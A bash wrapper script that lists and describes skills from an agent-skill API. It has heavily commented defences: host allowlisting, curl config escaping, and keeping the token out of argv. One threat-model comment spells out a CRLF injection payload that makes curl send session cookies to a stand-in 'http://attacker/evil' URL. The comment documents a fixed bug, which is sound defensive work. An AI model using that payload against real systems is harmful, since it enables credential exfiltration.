#!/usr/bin/env bash
set -euo pipefail

# lg_agent_list.sh — Agent Skill Gateway discovery wrapper.
#
#   lg_agent_list.sh                    # list every skill visible to this token
#   lg_agent_list.sh describe <skillId> # show one skill's params schema + example
#
# `describe` is a thin GET /agent/skills?skillId=<id>.
#
# NOTE (2026-08-03): the list is NO LONGER filtered by the caller's granted
# scopes. Every entry carries a `granted` boolean instead — read that to know
# whether you can actually call it; ungranted entries also carry
# `presetsGrantingScope`. Pass `?granted=true` for the old filtered shape.
# Execution authorization is unchanged: /agent/skills/execute still checks
# scope on every call, so a visible skill is not necessarily a callable one.
# Every skill entry in the response carries a `params` schema array
# ({name,in,required,type,example?,aliases?}) and a curated or auto-derived
# `exampleInvocation` string for the new flat command-line form — read
# these directly from the JSON to see which keys a skill accepts before
# calling lg_agent_exec.sh.

# Default to official domain (D1, 2026-09-15: flipped from lg-data.cc to
# privora.cn -- both serve this API path with a direct 200/no-redirect as of
# the 2026-09-15 probe in docs/plans/2026-09-15-agent-exec-wrapper-destination-
# and-allowlist-hardening.md, so this flip is documentation/code alignment,
# not a behavior change for unset-env callers).
BASE_URL="${LG_AGENT_BASE_URL:-https://privora.cn}"

# Client identity for the X-Privora-Client request header (advisory UX only: the
# server uses it to tell an old install it can upgrade; it is never an identity,
# scope or authorization input). These two literals describe privora-cn-quant;
# packaging stamps the staged copy via agent-skill/inject-client-version.sh (the
# privora-alert package ships this same script under its own id and version).
# test/client-version-script-constants.test.js fails if they drift from SKILL.md.
PRIVORA_CLIENT_ID="privora-cn-quant"
PRIVORA_CLIENT_VERSION="1.0.60"

# ── _validate_base_url: destination validation (D1) ─────────────────────────
# Copy of lg_agent_exec.sh's function of the same name (LA#3: each script
# must run standalone on any third-party agent host, so this is duplicated
# rather than sourced from a shared file -- same pattern as
# _curl_config_escape below being duplicated across all three scripts).
# THREAT MODEL (read before touching this function):
#   Defends against: LG_AGENT_BASE_URL being MISCONFIGURED or injected by an
#   upstream layer (a stray env var, a copy-pasted wrong default, a
#   compromised CI variable) so that this script's bearer credential is sent
#   to a host nobody intended. One env var used to be able to redirect it
#   silently -- this closes that.
#   Does NOT defend against: an attacker who has already gained the ability
#   to set arbitrary environment variables for this process, or to write to
#   its filesystem. That attacker can just as easily delete the sibling
#   allowed-skills.txt referenced below (falling back to umbrella semantics)
#   or skip this script entirely and curl the endpoint directly with the
#   same token. This is not a privilege boundary.
#   The narrow-package host pin below has NO server-side counterpart: the
#   backend can validate a token's scope, but has no way to know or
#   constrain which host a client chose to send that token to.
_validate_base_url() {
  local url="$1" scheme rest authority host host_lc narrow_allowlist host_allowed allowed_host_raw allowed_host_lc allowed_hosts_noglob_was_set
  # Scheme match is case-insensitive (RFC 3986 3.1: scheme names are
  # case-insensitive) via bracket-expression globs -- NOT by lowercasing a
  # copy of $url and matching against that, and NOT via `shopt -s
  # nocasematch` (global interpreter state that would also loosen the
  # host/domain `case` statements further down, which must stay literal).
  # `rest` is derived by stripping through the first literal "://" (which
  # contains no letters, so this strip is itself case-invariant) rather
  # than the scheme-specific prefix, so a mixed-case scheme like "HTTPS://"
  # or "Https://" still yields the exact original-case remainder -- this
  # function never rewrites $url itself, so the URL curl actually receives
  # (via the untouched $BASE_URL in the caller) is never altered here.
  case "$url" in
    [Hh][Tt][Tt][Pp][Ss]://*) scheme="https" ;;
    [Hh][Tt][Tt][Pp]://*)     scheme="http" ;;
    *)
      echo "Error: LG_AGENT_BASE_URL must start with http:// or https:// (got: ${url})" >&2
      return 1
      ;;
  esac
  rest="${url#*://}"
  # authority = everything up to the first '/', '?', or '#' -- so a trailing
  # slash is tolerated: the host is extracted BEFORE that slash, never by
  # taking "everything after ://".
  authority="${rest%%/*}"
  authority="${authority%%\?*}"
  authority="${authority%%#*}"
  if [[ "$authority" == *"@"* ]]; then
    echo "Error: LG_AGENT_BASE_URL must not contain embedded credentials (user:pass@host)" >&2
    return 1
  fi
  if [[ "$authority" == \[* ]]; then
    host="${authority#\[}"
    host="${host%%]*}"
  else
    host="${authority%%:*}"
  fi
  # Portable lowercase (LA REVISE 2026-09-15): "${host,,}" is a bash 4+
  # parameter-expansion operator. On bash 3.2 (frozen as /bin/bash on
  # macOS for licensing reasons -- one of the "any third-party agent host"
  # targets LA#3 exists for) this is a PARSE-TIME "bad substitution" error,
  # which kills the whole script (every skill call), not just this check.
  # `tr` gives the same result on bash 3.2/4/5, dash, and ksh.
  host_lc="$(printf '%s' "$host" | tr '[:upper:]' '[:lower:]')"

  if [[ "$scheme" == "http" ]]; then
    case "$host_lc" in
      localhost|127.0.0.1|::1) : ;;
      *)
        echo "Error: LG_AGENT_BASE_URL uses plaintext http:// against a non-loopback host (${host}); use https://, or point at localhost/127.0.0.1/[::1] for local testing." >&2
        return 1
        ;;
    esac
  fi

  # Host pin, NARROW PACKAGES ONLY: only enforced when this script ships
  # with a sibling allowed-skills.txt. privora-cn-quant ships no such file
  # and documents self-hosting, so this branch must never fire for it.
  narrow_allowlist="$(dirname "${BASH_SOURCE[0]}")/allowed-skills.txt"
  if [[ -f "$narrow_allowlist" ]]; then
    case "$host_lc" in
      privora.cn|www.privora.cn|lg-data.cc) : ;;
      *)
        echo "Error: this package ships allowed-skills.txt (a narrow release) and pins LG_AGENT_BASE_URL's host to the official domains; got '${host}'. This is a packaging-honesty check, not a substitute for server-side authorization." >&2
        return 1
        ;;
    esac
  else
    # Umbrella host opt-in (LA-closed D-a/D-b/D-c,
    # docs/plans/2026-09-15-umbrella-custom-host-optin.md): umbrella
    # packages (privora-cn-quant) ship no allowed-skills.txt and document
    # self-hosting (mcp-server/README.md), so by default only the official
    # domains + loopback are accepted here. LG_AGENT_ALLOWED_HOSTS lets a
    # caller ADD specific extra hosts -- it can only enumerate, never widen
    # to "accept anything" (this is not a validation on/off switch; see the
    # wildcard rejection below).
    case "$host_lc" in
      privora.cn|www.privora.cn|lg-data.cc|localhost|127.0.0.1|::1) : ;;
      *)
        host_allowed=""
        # `for word in $VAR` (unquoted) is subject to BOTH word-splitting AND
        # pathname expansion for '*', '?', and '[...]' character classes --
        # an entry of literally "*" (or "?", or "[abc]") would otherwise be
        # silently replaced by real filenames from the process's CWD before
        # it ever reaches the skip-wildcards check below, which
        # single-handedly defeats "no wildcards, ever" the moment CWD
        # happens to contain a file matching the pattern (verified
        # empirically: "*", "?", and "[wxyz]" ALL expand against a matching
        # real filename when run unguarded -- not just "*"). Suppressing
        # pathname expansion (glob) for the duration of this split closes
        # all three, while keeping the same whitespace-splitting semantics
        # as before.
        #
        # Tilde expansion ("~") and command-substitution syntax embedded in
        # the VALUE of a variable ("$(id)", a literal backtick pair) are
        # separate mechanisms from pathname expansion and are NOT affected
        # by `set -f` -- but they are also not a risk here: expanding
        # ${LG_AGENT_ALLOWED_HOSTS:-} does not re-parse its VALUE for tilde
        # or command substitution (verified empirically: both stay
        # byte-for-byte literal in a `for word in $VAR` context, so they
        # simply fail the exact-match comparison below like any other
        # non-matching string). See H4c/T-glob-metachars in
        # test/lg-agent-wrapper-destination-guard.test.js, which pins this
        # exact combination (pathname expansion suppressed here + the
        # comparison staying quoted below) as its own property, rather than
        # trusting the two mechanisms to keep agreeing by coincidence --
        # either one alone regressing would silently reopen this.
        #
        # Save/restore noglob explicitly (rather than assuming it starts
        # unset). The one real path that could otherwise skip the `set +f`
        # restore below is NOT a `return 1` inside this loop (there is none
        # -- rejection only ever happens once, after the loop) -- it is the
        # `allowed_host_lc="$(...)"` command-substitution assignment a few
        # lines down failing under `set -euo pipefail` (verified
        # empirically: `x="$(false)"` under `set -e` aborts the enclosing
        # function immediately, skipping everything after it, including
        # `set +f`). The `|| allowed_host_lc="$allowed_host_raw"` fallback on
        # that line closes this structurally: the assignment can no longer
        # report a non-zero status to `set -e` (verified: `x="$(false)" ||
        # x="fallback"` does not trip `set -e`), so `set +f` below is now
        # unconditionally reached on every iteration of this loop.
        allowed_hosts_noglob_was_set=""
        case "$-" in *f*) allowed_hosts_noglob_was_set=1 ;; esac
        set -f
        for allowed_host_raw in ${LG_AGENT_ALLOWED_HOSTS:-}; do
          # No wildcards, ever: an entry containing '*', or an empty entry
          # (stray whitespace / unset var), is invalid and is SKIPPED --
          # never treated as "match everything". LG_AGENT_ALLOWED_HOSTS="*"
          # must still reject every non-official host, not silently reopen
          # the umbrella's old "any syntactically valid https host" hole.
          # ('?' and '[...]' entries are NOT skipped here -- they fall
          # through to the quoted comparison below, which rejects them as
          # ordinary literal strings; see the comment above this loop for
          # why that is safe.)
          case "$allowed_host_raw" in
            ''|*'*'*) continue ;;
          esac
          # Same portable-lowercase mechanism as host_lc above (no
          # bash-4-only ${var,,}) -- comparison is case-insensitive by
          # design, via a quoted `==` (literal string compare, NOT a glob
          # match -- an unquoted RHS here would let a wildcard entry that
          # slipped past the skip above match anything).
          allowed_host_lc="$(printf '%s' "$allowed_host_raw" | tr '[:upper:]' '[:lower:]')" || allowed_host_lc="$allowed_host_raw"
          if [[ "$host_lc" == "$allowed_host_lc" ]]; then
            host_allowed=1
            break
          fi
        done
        [[ -n "$allowed_hosts_noglob_was_set" ]] || set +f
        if [[ -z "$host_allowed" ]]; then
          echo "Error: LG_AGENT_BASE_URL host '${host}' is not an official domain (privora.cn, www.privora.cn, lg-data.cc) or loopback (localhost, 127.0.0.1, [::1]); set LG_AGENT_ALLOWED_HOSTS=\"${host}\" (whitespace-separated, exact match, case-insensitive, no wildcards) to opt in for a self-hosted deployment." >&2
          return 1
        fi
        ;;
    esac
  fi
  return 0
}

_validate_base_url "$BASE_URL" || exit 1

: "${LG_AGENT_TOKEN:?LG_AGENT_TOKEN is required}"

# ── _curl_config_escape: safe embedding of an untrusted value into curl's
# -K config mini-language (found in #1410's own LA exit review) ────────────────────────────────────────
# Copy of lg_agent_exec.sh's function of the same name (LA#3: each script
# must run standalone on any third-party agent host, so this is duplicated
# rather than sourced from a shared file -- same pattern as
# _validate_base_url already being duplicated across these scripts).
# THREAT MODEL: `-K -` reads a small curl-specific config LANGUAGE off
# stdin, not raw bytes. A `header = "..."` line is a double-quoted STRING
# in that language, and curl's own config parser recognizes `\"` and `\\`
# as escapes inside it -- so splicing an untrusted value into that string
# with ZERO escaping lets the value's own `"`, `\`, or embedded CR/LF
# characters break out of the intended field and inject a NEW config
# directive. LA reproduced this directly against the real
# lg_agent_approval.sh (raw socket capture, not a mockup):
#   - a cookie value containing `"` silently TRUNCATES at the quote --
#     wrong data reaches the server with no error;
#   - a cookie value containing CRLF + `header = "X-Injected: pwned"` gets
#     that header ACTUALLY INJECTED into the real request;
#   - a cookie value containing CRLF + `url = "http://attacker/evil"`
#     makes curl issue a SECOND request to that attacker-chosen URL,
#     carrying the real Cookie and X-CSRF-Token -- session credential
#     exfiltration to an address the attacker picked, not this script's
#     caller.
# This is the SAME primitive as #1410's trap-reparse bug in a different
# spot: an untrusted string is spliced into a mini-language stream that is
# later RE-PARSED by its consumer (there: the shell parsing a trap string
# at fire time; here: curl's own `-K` config parser). LG_AGENT_TOKEN /
# LG_AGENT_COOKIE_HEADER / LG_AGENT_CSRF_TOKEN are all documented as
# caller-supplied arbitrary strings with only a non-empty check -- no
# format validation -- so all three routes reach this, in all three
# scripts (#1408's lesson applies unmodified: fixing only one script's
# copy is not a fix).
# THE FIX (LA-verified empirically, both parts required):
#   1. REJECT (never escape) a value containing CR or LF outright. Even a
#      correctly backslash-escaped newline BYTE still splits the config
#      stream into two lines and starts a new directive when curl parses
#      it -- escaping cannot neutralize a raw newline in this
#      mini-language, only rejecting the value can.
#   2. Escape ORDER MATTERS: backslash first (`\` -> `\\`), THEN quote
#      (`"` -> `\"`). curl's own `-K` quoted-string parser round-trips
#      both escapes byte-for-byte ONLY in this order -- the reverse order
#      reintroduces a way to forge a `\"` sequence that curl decodes as an
#      unescaped, string-terminating quote (verified).
# Prints the escaped value on stdout on success. On a CR/LF value, prints
# an error to stderr and returns 1 -- EVERY caller MUST check this exit
# status BEFORE the resulting `-K -` pipeline is ever started (checking it
# only via `set -o pipefail` on the pipeline itself is NOT enough: an
# empty/short stdin still lets curl run using its OTHER, non-piped
# arguments and possibly succeed, silently downgrading to an
# under-authenticated request instead of failing loudly).
_curl_config_escape() {
  local v="$1"
  if [[ "$v" == *$'\r'* || "$v" == *$'\n'* ]]; then
    echo "Error: this credential value contains a CR or LF byte, which cannot be safely embedded in curl's -K config stream -- refusing rather than risk a truncated or injected request." >&2
    return 1
  fi
  v="${v//\\/\\\\}"
  v="${v//\"/\\\"}"
  printf '%s' "$v"
}

# Escaped/validated ONCE, in the main shell, BEFORE `_auth_curl_config` is
# ever piped into curl: if this fails, `exit 1` here aborts the WHOLE
# script. Doing the check only on the far side of the pipe risks
# `set -o pipefail` masking it -- an empty/short stdin still lets curl run
# with its other, non-piped arguments and possibly exit 0.
LG_AGENT_TOKEN_ESC="$(_curl_config_escape "$LG_AGENT_TOKEN")" || exit 1
PRIVORA_CLIENT_HEADER_ESC="$(_curl_config_escape "${PRIVORA_CLIENT_ID}/${PRIVORA_CLIENT_VERSION}")" || exit 1

# ── Client-update hint (advisory only) ──────────────────────────────────────
# The server answers GET /agent/skills* with X-Privora-Client-Status /
# X-Privora-Client-Upgrade response headers when the X-Privora-Client header
# this script sends names a version older than the published one. This function
# turns those headers into ONE stderr line. It is UX only: it never changes the
# exit status, stdout, or the request, and every failure inside it is silent.
# Everything printed is re-validated here (ASCII allow-lists), never echoed raw.
#
# Wiring: curl dumps response headers with `-D -`, i.e. ahead of the body on
# stdout, and _privora_split_response (below) peels the header block(s) off the
# front of that stream and hands the rest through to stdout unchanged. No temp
# file (see #1411) and no process substitution (curl.exe under Git Bash cannot
# open the /proc/<pid>/fd/N path bash substitutes for it).
#
# outdated    -> at most once per day per (client, latest), tracked by a stamp file
#                under ${XDG_CACHE_HOME:-$HOME/.cache}/privora/
# unsupported -> every time
#
# Stamp-file hygiene (this script also handles the bearer token, so it does not
# write to a path it has not vetted): a symlinked privora/ directory or stamp file
# is refused (the hint is simply printed, nothing is written); the stamp is only
# ever created when absent (noclobber, O_EXCL); a stale stamp is removed (rm never
# follows a link) before being recreated; any write failure is swallowed and the
# hint degrades to "print every time".
_privora_hint_due() {
  local base="${XDG_CACHE_HOME:-}" dir f
  if [[ -z "$base" && -n "${HOME:-}" ]]; then base="$HOME/.cache"; fi
  [[ -n "$base" ]] || return 0
  dir="$base/privora"
  f="$dir/client-update-$1-$2"
  if [[ -L "$dir" || -L "$f" ]]; then return 0; fi
  if [[ -f "$f" ]]; then
    if [[ -n "$(find "$f" -mmin -1440 2>/dev/null)" ]]; then return 1; fi
    rm -f "$f" 2>/dev/null || return 0
  fi
  ( umask 077; mkdir -p "$dir" && set -C && : > "$f" ) 2>/dev/null || true
  return 0
}

# $1 = the final response's header lines (CR already stripped), newline separated.
# bash 3.2 (macOS /bin/bash) is a supported target of these scripts: no ${var,,},
# no `read -N`, no associative arrays. Header names are matched with case patterns.
_privora_client_hint() {
  set +eu   # bash 3.2 treats an empty "${arr[@]}" as unbound under -u
  local line status="" upgrade="" tok key val st="" cl="" cur="" latest="" note="" pin=""
  local re_ver='^[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}$'
  local re_cl='^[a-z0-9-]{1,40}$'
  local re_npm='^npm install -g https://privora\.cn/downloads/privora-mcp-server-[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.tgz$'
  local -a toks
  while IFS= read -r line || [[ -n "$line" ]]; do
    case "$line" in
      [Xx]-[Pp][Rr][Ii][Vv][Oo][Rr][Aa]-[Cc][Ll][Ii][Ee][Nn][Tt]-[Ss][Tt][Aa][Tt][Uu][Ss]:*)  status="${line#*:}" ;;
      [Xx]-[Pp][Rr][Ii][Vv][Oo][Rr][Aa]-[Cc][Ll][Ii][Ee][Nn][Tt]-[Uu][Pp][Gg][Rr][Aa][Dd][Ee]:*) upgrade="${line#*:}" ;;
    esac
  done <<< "$1"
  [[ -n "$status" ]] || return 0
  IFS=';' read -ra toks <<< "$status"
  for tok in "${toks[@]}"; do
    tok="${tok#"${tok%%[![:space:]]*}"}"; tok="${tok%"${tok##*[![:space:]]}"}"
    key="${tok%%=*}"; val="${tok#*=}"
    case "$key" in
      status) st="$val" ;;
      client) cl="$val" ;;
      current) cur="$val" ;;
      latest) latest="$val" ;;
    esac
  done
  upgrade="${upgrade#"${upgrade%%[![:space:]]*}"}"; upgrade="${upgrade%"${upgrade##*[![:space:]]}"}"
  [[ "$st" == "outdated" || "$st" == "unsupported" ]] || return 0
  [[ "$cl" =~ $re_cl ]] || return 0
  [[ "$cur" =~ $re_ver ]] || return 0
  [[ "$latest" =~ $re_ver ]] || return 0
  # Only two exact upgrade-command shapes are ever printed; anything else is dropped silently.
  if [[ "$upgrade" == "clawhub update $cl" ]]; then
    pin="（如果曾 clawhub pin 过，请先 unpin）"
  elif [[ "$upgrade" =~ $re_npm ]]; then
    :
  else
    return 0
  fi
  if [[ "$st" == "outdated" ]]; then
    _privora_hint_due "$cl" "$latest" || return 0
  else
    note="（当前版本已不再受支持）"
  fi
  printf '[privora] 客户端可升级: %s 当前 %s，最新 %s%s。升级命令: %s%s\n' "$cl" "$cur" "$latest" "$note" "$upgrade" "$pin" >&2
  return 0
}

# Reads curl's `-D -` stream on stdin. A response always starts with a header block
# (status line, header lines, blank line); there may be several blocks in front of
# the real one: an interim 1xx, or a proxy's "200 Connection established". Only those
# two shapes make us read another block. After the final block the rest of the stream
# is the body and is copied with cat, untouched (so a body that happens to begin with
# "HTTP/" is never mistaken for headers). The final block goes to _privora_client_hint.
# If the first line is not a status line at all (no header dump), it is passed through
# with the rest. Reading is `read -r` line by line, which does not read ahead on a pipe.
# Known limitation: a proxy that tunnels over HTTP/2 CONNECT gives no reason phrase, so its
# "HTTP/2 200" is taken as the final header block and the real response's headers come out
# as part of the body. Nothing is lost from stdout; it just gains those header lines.
# Never fails; curl's own exit status is preserved by the caller's pipefail.
_privora_split_response() {
  set +eu   # bash 3.2 treats an empty "${arr[@]}" as unbound under -u
  local line status_line code hdrs="" more=1 rc
  while [[ "$more" -eq 1 ]]; do
    more=0
    hdrs=""
    IFS= read -r status_line
    rc=$?
    if [[ "$rc" -ne 0 && -z "$status_line" ]]; then return 0; fi   # empty stream
    case "$status_line" in
      HTTP/*) ;;
      *)
        if [[ "$rc" -eq 0 ]]; then printf '%s\n' "$status_line"; else printf '%s' "$status_line"; fi
        cat
        return 0
        ;;
    esac
    code="${status_line#* }"; code="${code%% *}"; code="${code%$'\r'}"
    case "$code" in 1[0-9][0-9]) more=1 ;; esac
    case "$status_line" in *[Cc]onnection\ [Ee]stablished*) more=1 ;; esac
    while IFS= read -r line; do
      line="${line%$'\r'}"
      [[ -z "$line" ]] && break
      hdrs="${hdrs}${line}"$'\n'
    done
  done
  cat
  if [[ -n "$hdrs" ]]; then _privora_client_hint "$hdrs"; fi
  return 0
}

usage() {
  echo "Usage:" >&2
  echo "  $0                      # list all skills visible to this token" >&2
  echo "  $0 describe <skillId>   # show one skill's params schema + example" >&2
  exit 1
}

# ── _auth_curl_config: Authorization header via curl's stdin config (#1410, B) ──
# THREAT MODEL: `-H "Authorization: Bearer ${LG_AGENT_TOKEN}"` puts the
# bearer token in THIS process's own argv. Reading another process's argv on
# the same host (Linux /proc/*/cmdline; a Windows process listing) needs no
# elevation and no write capability at all -- the bar is just "any other
# local principal", which is STRICTLY LOWER than "can already set this
# process's env vars or write its filesystem" (the bar #1408's
# destination-validation disclaimer is about, in _validate_base_url above).
# That disclaimer does not cover this; do not cite it here. Piping
# `header = "Authorization: Bearer ..."` into `curl -K -` keeps the token out
# of argv entirely -- it travels over the pipe as bytes curl reads on its
# OWN stdin as configuration, never as a command-line argument. `-K` (config
# from stdin) is old enough to work on every curl version this script
# targets (LA#3), unlike `--expand-header` (curl >= 8.3, #1410 design doc's
# path A, deferred) -- no feature probe needed.
# `printf` below MUST be the BARE builtin -- never `command printf`, never
# an absolute path like `/usr/bin/printf`. A bare `printf` resolves to
# bash's (and dash's) own BUILTIN on every host tested here (`type -a
# printf` shows both a builtin and `/usr/bin/printf` present; `bash -x`
# confirms the bare call forks no child process), so the token text never
# becomes any process's argv, including printf's own. `command printf` or a
# hardcoded path would fork a real external process and put the token right
# back into THAT process's argv -- exactly what this change exists to
# prevent. A grep guard in the test suite fails if this script regresses to
# `command printf` or an absolute-path printf.
_auth_curl_config() {
  printf 'header = "Authorization: Bearer %s"\n' "$LG_AGENT_TOKEN_ESC"
  printf 'header = "X-Privora-Client: %s"\n' "$PRIVORA_CLIENT_HEADER_ESC"
}

if [[ $# -eq 0 ]]; then
  _auth_curl_config | curl -sS -K - -D - "${BASE_URL}/agent/skills" \
    -H "Accept: application/json" | _privora_split_response
  exit 0
fi

if [[ "$1" != "describe" ]]; then
  usage
fi
if [[ $# -lt 2 ]]; then
  usage
fi
SKILL_ID="$2"

_auth_curl_config | curl -sS -K - -D - "${BASE_URL}/agent/skills?skillId=$(printf '%s' "$SKILL_ID" | sed -e 's/ /%20/g')" \
  -H "Accept: application/json" | _privora_split_response
